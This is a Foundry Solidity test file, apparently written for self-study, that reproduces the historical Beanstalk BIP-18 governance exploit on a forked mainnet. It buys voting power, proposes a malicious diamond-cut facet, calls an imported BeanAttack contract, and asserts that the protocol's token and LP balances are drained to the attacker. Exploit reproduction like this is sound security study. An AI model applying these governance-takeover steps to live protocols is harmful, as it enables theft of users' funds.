// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.13;

import {Test, console} from "forge-std/Test.sol";
import {BeanAttack, InitBip18} from "../../src/Beanstalk/BeanAttack.sol";
// import "@openzeppelin/contracts/token/ERC20/ERC20.sol";
import "@openzeppelin/contracts/interfaces/IERC20.sol";
import "@openzeppelin/contracts/token/ERC20/utils/SafeERC20.sol";
import "@uniswap-v2-periphery/contracts/interfaces/IUniswapV2Router02.sol";
import "@uniswap-v2-core/contracts/interfaces/IUniswapV2Pair.sol";


interface IBeanstalk {
    function propose(
        IDiamondCut.FacetCut[] calldata _diamondCut,
        address _init,
        bytes calldata _calldata,
        uint8 _pauseOrUnpause
    ) external;
    // function canPropose() external;
    // function notTooProposed(),

    function vote(uint32 _bip) external;

    function emergencyCommit(uint32 _bip) external;
    function balanceOfRoots(address) external view returns (uint256);
    function totalRoots() external view returns (uint256);
    function depositBeans(uint256 _amount) external;
    function rootsFor(uint32 bipId) external view returns (uint256);
}

interface IDiamondCut {
    enum FacetCutAction { Add, Replace, Remove }

    struct FacetCut {
        address facetAddress;
        FacetCutAction action;
        bytes4[] functionSelectors;
    }
}

interface ICurvePool {
   function add_liquidity(uint256[2] memory amounts, uint256 min_mint_amount) external;
   function add_liquidity(uint256[3] memory amounts, uint256 min_mint_amount) external;
   function add_liquidity(uint256[4] memory amounts, uint256 min_mint_amount) external;
 
   function remove_liquidity_imbalance(
       uint256[3] memory amounts,
       uint256 max_burn_amount
   ) external;
 
   function remove_liquidity_one_coin(
       uint256 token_amount,
       int128 i,
       uint256 min_amount
   ) external;
}

//trying to figure out how ChatGpt got the totalroots and balanceOfRoots functions
// Since Bip.Sol have them internal, they are defined in some other facet
interface IDiamondLoupe {
    function facetAddress(bytes4 selector) external view returns (address);
}

interface IWETH is IERC20 {
    function deposit() external payable;
    function withdraw(uint256) external;
}

interface IGovernanceView {
    function bip(uint32 bipId) external view returns (Bip memory);
    function numberOfBips() external view returns (uint32);
    function activeBips() external view returns (uint32[] memory);
    function bipCalldata(uint32 bipId) external view returns (bytes memory);
    function bipDiamondCut(uint32 bipId) external view returns (IDiamondCut.FacetCut[] memory);
    function bipInit(uint32 bipId) external view returns (address);
    struct Bip {
        address proposer;
        uint32 start;
        uint32 period;
        bool executed;
        int pauseOrUnpause;
        uint128 timestamp;
        uint256 roots;
        uint256 endTotalRoots;
    }   
    
}

interface IDeterministicDeployer {
    function deploy(bytes memory bytecode, bytes32 salt) external;
}

contract beanHackTest is Test {

    using SafeERC20 for IERC20;

    IBeanstalk beanStalk = IBeanstalk(0xC1E088fC1323b20BCBee9bd1B9fC9546db5624C5); // BeanStalk contract address
    IUniswapV2Router02 UniswapV2Router = IUniswapV2Router02(0x7a250d5630B4cF539739dF2C5dAcb4c659F2488D); // UniswapV2Router02 contract address
    IUniswapV2Pair UniswapBEAN3 = IUniswapV2Pair(0x87898263B6C5BABe34b4ec53F22d98430b91e371);

    IERC20 bean = IERC20(0xDC59ac4FeFa32293A95889Dc396682858d52e5Db); // BEAN token address
    IERC20 dai = IERC20(0x6B175474E89094C44Da98b954EedeAC495271d0F);
    IERC20 usdc = IERC20(0xA0b86991c6218b36c1d19D4a2e9Eb0cE3606eB48);
    IERC20 usdt = IERC20(0xdAC17F958D2ee523a2206206994597C13D831ec7);
    IERC20 threeCrv = IERC20(0x3a70DfA7d2262988064A2D051dd47521E43c9BdD);
    IWETH weth = IWETH(0xC02aaA39b223FE8D0A0e5C4F27eAD9083C756Cc2); // WETH token address
    IERC20 lusd = IERC20(0x5f98805A4E8be255a32880FDeC7F6728C6568bA0); // LUSD token address
    ICurvePool BEAN3CRV_f = ICurvePool(0x3a70DfA7d2262988064A2D051dd47521E43c9BdD);
    ICurvePool BEANLUSD_F = ICurvePool(0xD652c40fBb3f06d6B58Cb9aa9CFF063eE63d465D);

    address attacker = makeAddr("attacker");
    address UkraineWallet = makeAddr("ukraineWallet");

    uint256 blockNumber;
    uint256 INITIAL_BLOCK_NUMBER = 14595905; // Block number to fork from - before bip proposal cant actually do this because the deposit function wasn't implemneted in the facet yet or its different from the one the hacker used
    // uint256 INITIAL_BLOCK_NUMBER = 14602789; // Block number right before attack
    // uint256 INITIAL_BLOCK_NUMBER = 14602791; // Block of attack: 14602790
    uint256 INITIAL_ATTACKER_BALANCE = 70;

    modifier checkSolvedByPlayer() {
        vm.startPrank(attacker, attacker);
        _;
        vm.stopPrank();
        _isSolved();
    }

    function setUp() public {
        // Fork from mainnet state at specific block
        vm.createSelectFork((vm.envString("MAINNET_FORKING_URL")), INITIAL_BLOCK_NUMBER);
        blockNumber = block.number;
        console.log("Forked block number: %s", blockNumber);
        vm.deal(attacker, INITIAL_ATTACKER_BALANCE); // Give attacker some ether for testing
    }


    function test_assertInitialState() public {
        // Check initial state of the Beanstalk contract
        uint256 initialBalance = address(beanStalk).balance;
        console.log("Initial Beanstalk balance: %s", initialBalance);
        assertEq(block.number, INITIAL_BLOCK_NUMBER, "Block number not right");

        // Check that the Beanstalk address has code
        uint256 codeSize;
        address beanstalkAddr = address(beanStalk);
        assembly {
            codeSize := extcodesize(beanstalkAddr)
        }
        console.log("Beanstalk code size: %s", codeSize);
        assertGt(codeSize, 0, "Beanstalk proxy has no code");

        // Try calling a known method (we expect this to revert due to proposal ID being invalid)
        vm.expectRevert();
        beanStalk.emergencyCommit(99999); // some invalid bip just to ensure function exists
        console.log("Beanstalk emergencyCommit function exists and reverts as expected");
        // list_balances(address(beanStalk));
        // list_balances(attacker);
        assertEq(attacker.balance, INITIAL_ATTACKER_BALANCE, "Attacker balance not right");
    }

    // function test_attack1() public view {
    //     IGovernanceView governanceView = IGovernanceView(0xC1E088fC1323b20BCBee9bd1B9fC9546db5624C5);

    //     uint256 num = governanceView.numberOfBips();
        // uint32[] memory activeBips = governanceView.activeBips();
        // console.log("Number of BIPs: %s", num);
        // console.log("Active BIPs:", activeBips.length);
    //     uint32 activeBip;
    //     for (uint32 i = 0; i < activeBips.length; i++)
    //     {
    //         console.log("ActiveBIP %s", activeBips[i]);
    //         activeBip = activeBips[i];
    //         // activeBip = 0;
    //     }

    //     // uint32 bipId = 1; // Example BIP ID to check

    //     IGovernanceView.Bip memory bipData = governanceView.bip(18);
    //     console.log("Active BIP details:");
    //     // console.log("BIP ID: %s", activeBip);
    //     console.log("Proposer: %s", bipData.proposer);
    //     console.log("Roots: %s", bipData.roots);
    //     console.log("End Total Roots: %s", bipData.endTotalRoots);
    //     console.log("Start: %s", bipData.start);
    //     console.log("Period: %s", bipData.period);
    //     console.log("Pause/Unpause: %s", bipData.pauseOrUnpause);
    //     console.log("Executed: %s", bipData.executed);
        
    // //     assertTrue(bipData.proposer != address(0), "Proposer address is zero");        

    // }
    function test_attack() public checkSolvedByPlayer{

        // BeanAttack beanattack = new BeanAttack{value: 69}();    

        

        console.log("Attacker roots:", beanStalk.balanceOfRoots(attacker));
        console.log("Total roots:", beanStalk.totalRoots());
        

        // I think attacker used a loan or maybe a swap **NEXT TO DO**
        vm.deal(attacker, 101 ether);
        //i think we implement deal to player then try to send to attacker through synapse

        // list_balances(address(UniswapV2Router));

        console.log("Attacker's initial balance: %s", attacker.balance);
        console.log("attackers weth balance: %s", weth.balanceOf(attacker));

        // weth.deposit{value: 100 ether}(); // Deposit 1 ETH to WETH - testing

        address[] memory path = new address[](2);
        path[0] = address(weth);
        path[1] = address(bean);

        UniswapV2Router.swapExactETHForTokens{value: 73 ether}(
            211000000000, //this is the number the attacker used... I'm suspecting he reverse-engineered this token number for the amount he needed to propose but Im gonna have to figure this out as I go
            path,
            attacker,
            block.timestamp
        );

        // For testing how mcuh Stalk I need
        // UniswapV2Router.swapExactETHForTokens{value: 100 ether}(
        //     220000000000, //this is the number the attacker used... I'm suspecting he reverse-engineered this token number for the amount he needed to propose but Im gonna have to figure this out as I go
        //     path,
        //     attacker,
        //     block.timestamp
        // );


        console.log('Attacker bean balance after swap: %s', bean.balanceOf(attacker));

        bean.approve(address(beanStalk), type(uint256).max); // Approve Beanstalk to spend BEAN tokens
        beanStalk.depositBeans(bean.balanceOf(attacker)); // Deposit BEAN tokens into Beanstalk ( I think this is like a wrapper function specifally for bean token?)
        //also the exact depositbean number is differnet I guess due to "slippage" or reserve differenecs or whatever
        //but Im pretty sure he just did "balanceOf" and not necessarily an exact amount

        InitBip18 bip18 = new InitBip18(attacker, UkraineWallet);
        console.log("Bip18 address: %s", address(bip18));
        BeanAttack beanattack = new BeanAttack{value: 69}(address(beanStalk)); // Deploy the attack contract with some initial ether
        IGovernanceView governanceView = IGovernanceView(0xC1E088fC1323b20BCBee9bd1B9fC9546db5624C5);

        IDiamondCut.FacetCut[] memory cut = new IDiamondCut.FacetCut[](1);
        bytes4[] memory selectors = new bytes4[](1);
        selectors[0] = BeanAttack.attack.selector;

        cut[0] = IDiamondCut.FacetCut({
            facetAddress: address(beanattack),
            action: IDiamondCut.FacetCutAction.Add,
            functionSelectors: selectors
        });

        // bytes4 selector = IBeanstalk.balanceOfRoots.selector;
        // address facet = loupe.facetAddress(selector);
        // console.log("Facet for balanceOfRoots: %s", facet); //found it 0x448d330AfFA0Ad31264c2E6A7b5d2bF579608065
        

        // Propose the attack
        beanStalk.propose(
            cut,
            address(beanattack), // Init address
            abi.encodeWithSelector(BeanAttack.attack.selector), // Call data
            0 // Pause or unpause (0 means no pause)
        );
        uint256 num = governanceView.numberOfBips();
        uint32[] memory activeBips = governanceView.activeBips();
        console.log("Number of BIPs: %s", num);
        console.log("Active BIPs:", activeBips.length);
        // int32 activeBip;
        // for (uint32 i = 0; i < activeBips.length; i++)
        // {
        //     console.log("ActiveBIP %s", activeBips[i]);
        //     // activeBip = activeBips[i];
        //     // activeBip = 0;
        // }

        // uint32 targetBip = 18;
        // console.log("Target BIP to vote on: %s", targetBip);
        // console.log("Attacker Roots before vote:", beanStalk.balanceOfRoots(attacker));
        // console.log("Total Roots before vote:", beanStalk.totalRoots());
        address fresh = makeAddr("fresh");
        vm.startPrank(fresh, fresh);
        vm.deal(fresh, 1000000 ether); // Give fresh some ether for testing
        UniswapV2Router.swapExactETHForTokens{value: 999999 ether}(
            0, // set minOut to 0 for debugging
            path,
            fresh,
            block.timestamp
        );
        bean.approve(address(beanStalk), type(uint256).max);
        beanStalk.depositBeans(bean.balanceOf(fresh));
        vm.stopPrank();

        vm.warp(block.timestamp + 3600 * 72); // Warp time to simulate voting period
        vm.roll(block.number + 1);
        
        // vm.startPrank(fresh, fresh);
        // vm.deal(fresh, 1000000 ether);
        // UniswapV2Router.swapExactETHForTokens{value: 999999 ether}(
        //     0, // set minOut to 0 for debugging
        //     path,
        //     fresh,
        //     block.timestamp
        // );

        // bean.approve(address(beanStalk), type(uint256).max);
        // beanStalk.depositBeans(bean.balanceOf(fresh));

        // beanStalk.vote(18);
        // vm.stopPrank();
        // vm.startPrank(attacker, attacker);
        // 9561706492154594085869357
        // 94994215931362181566369674271

        


        // //emergency commit logic testing
        // vm.deal(UkraineWallet, 1000 ether);
        // vm.startPrank(UkraineWallet); // impersonate the contract

        // UniswapV2Router.swapExactETHForTokens{value: 999 ether}(
        //     0, // set minOut to 0 for debugging
        //     path,
        //     UkraineWallet,
        //     block.timestamp
        // );

        // bean.approve(address(beanStalk), type(uint256).max);
        // beanStalk.depositBeans(bean.balanceOf(UkraineWallet));

        // // vm.warp(block.timestamp + 3600*24);

        // // console.log("Attacker Roots:", beanStalk.balanceOfRoots(attacker));

        // // after vm.warp(...)
        
        // // beanStalk.vote(18); // triggers endTotalRoots to finalize
        // vm.stopPrank();

        // beanStalk.vote(18); // Vote for the BIP with ID 18
        // console.log("Voted for BIP 18");

        // uint256 rootsfor = beanStalk.rootsFor(18);
        // console.log("Roots for BIP 18:", rootsfor);

        // uint256 bipVotePercent = (rootsfor * 1e18) / beanStalk.totalRoots();
        // console.log("BIP 18 Vote Percent:", bipVotePercent);
        // console.log("Bip 18 Vote Percent (in percentage):", bipVotePercent / 1e16, "%");


        // IGovernanceView.Bip memory bipData = governanceView.bip(18);
        // console.log("End Total Roots:", bipData.endTotalRoots);

        // Give the contract some tokens to repay flash loan fees for development
                
        // deal(address(usdt), address(beanattack), 136_000e6);
        // deal(address(dai), address(beanattack), 316_000e18);
        // deal(address(usdc), address(beanattack), 451_000e6);
        // deal(address(bean), address(beanattack), 96592630893);
        // deal(address(lusd), address(beanattack), 36183964512); // 35 million LUSD to cover the SushiSwap flash loan + fee

        //Im getting insufficent liquidity when I try to swap the 32M Bean the attacker did and idk if there's another step im missing
        // but Im pretty sure he just executed the flash loan... M
        deal(address(bean), address(UniswapBEAN3), 33_000_000*1e6); // so just giving the pool some more bean liquidity to avoid insufficient liquidity error 
        deal(address(weth), address(UniswapBEAN3), 11_000*1e18); // also giving some WETH to the pool to avoid insufficient liquidity error
        // console.log("uniswapBean3 liquidity balance before sync: %s", UniswapBEAN3.balanceOf(address(UniswapBEAN3)));
        // console.log("uniswapBean3 liquidity balance before sync: %s", UniswapBEAN3.totalSupply());
        // // console.log("uniswapBean3 liquidity balance before sync: %s", UniswapBEAN3.getReserves());
        // console.log("uniswapbean3 ETH balance before sync: %s", address(UniswapBEAN3).balance);
        // // deal(address(threeCrv), address(UniswapBEAN3), 10_000_000e18); // also giving some 3crv to the contract to avoid insufficient liquidity error
        // //nvm just needed the sync dont need to deposit CRV
        UniswapBEAN3.sync();
        // console.log("uniswapBean3 liquidity after before sync: %s", UniswapBEAN3.balanceOf(address(UniswapBEAN3)));
        // console.log("uniswapBean3 liquidity after before sync: %s", UniswapBEAN3.totalSupply());
        // console.log("uniswapbean3 ETH balance after sync: %s", address(UniswapBEAN3).balance);

        console.log("attacker contract address:", address(beanattack));
        list_balances(address(beanattack));

        beanattack.run();


        // beanStalk.emergencyCommit(18); // Commit to the BIP with ID 18
        console.log("Emergency commit done for BIP 18");
    }

    function _isSolved() internal view {
        // IERC20 bean = IERC20(0xDC59ac4FeFa32293A95889Dc396682858d52e5Db); // BEAN token address
        // IERC20 dai = IERC20(0x6B175474E89094C44Da98b954EedeAC495271d0F);
        // IERC20 usdc = IERC20(0xA0b86991c6218b36c1d19D4a2e9Eb0cE3606eB48);
        // IERC20 usdt = IERC20(0xdAC17F958D2ee523a2206206994597C13D831ec7);
        // IERC20 threeCrv = IERC20(0x3a70DfA7d2262988064A2D051dd47521E43c9BdD);
        // IWETH weth = IWETH(0xC02aaA39b223FE8D0A0e5C4F27eAD9083C756Cc2); // WETH token address
        // IERC20 lusd = IERC20(0x5f98805A4E8be255a32880FDeC7F6728C6568bA0); // LUSD token address
        // IERC20 BEAN3CRV_f = IERC20(0x3a70DfA7d2262988064A2D051dd47521E43c9BdD);
        // IERC20 BEANLUSD_F = IERC20(0xD652c40fBb3f06d6B58Cb9aa9CFF063eE63d465D);
        IERC20 uniSwapV2ERC = IERC20(0x87898263B6C5BABe34b4ec53F22d98430b91e371);

        
        assertEq(bean.balanceOf(address(beanStalk)), 0, "Beanstalk BEAN balance should be drained");
        assertEq(threeCrv.balanceOf(address(beanStalk)), 0, "Beanstalk 3CRV balance should be drained");
        assertEq(IERC20(address(BEAN3CRV_f)).balanceOf(address(beanStalk)), 0, "Beanstalk BEAN:3CRV LP balance should be drained");
        assertEq(IERC20(address(BEANLUSD_F)).balanceOf(address(beanStalk)), 0, "Beanstalk BEAN:LUSD LP balance should be drained");
        assertEq(uniSwapV2ERC.balanceOf(address(beanStalk)), 0, "Beanstalk Uniswap BEAN:WETH LP balance should be drained");
        
        assertGt(attacker.balance, 23_500*1e18, "Attacker should have at least ~23/24k WETH");

    }
    // Function to list balances of various tokens for a given address
    function list_balances(address _adr) internal  view{
        uint256 beanBalance = bean.balanceOf(_adr);
        uint256 threeCrvBalance = threeCrv.balanceOf(_adr);
        uint256 usdcBalance = usdc.balanceOf(_adr);
        uint256 usdtBalance = usdt.balanceOf(_adr);
        uint256 daiBalance = dai.balanceOf(_adr);

        console.log("Balances for address %s:", _adr);
        console.log("ETH balance: %s", address(_adr).balance);
        console.log("BEAN balance: %s", beanBalance);
        console.log("BEAN:3CRV LP balance: %s", threeCrvBalance);
        console.log("USDC balance: %s", usdcBalance);
        console.log("USDT balance: %s", usdtBalance);
        console.log("DAI balance: %s", daiBalance);
        
    }
    
}
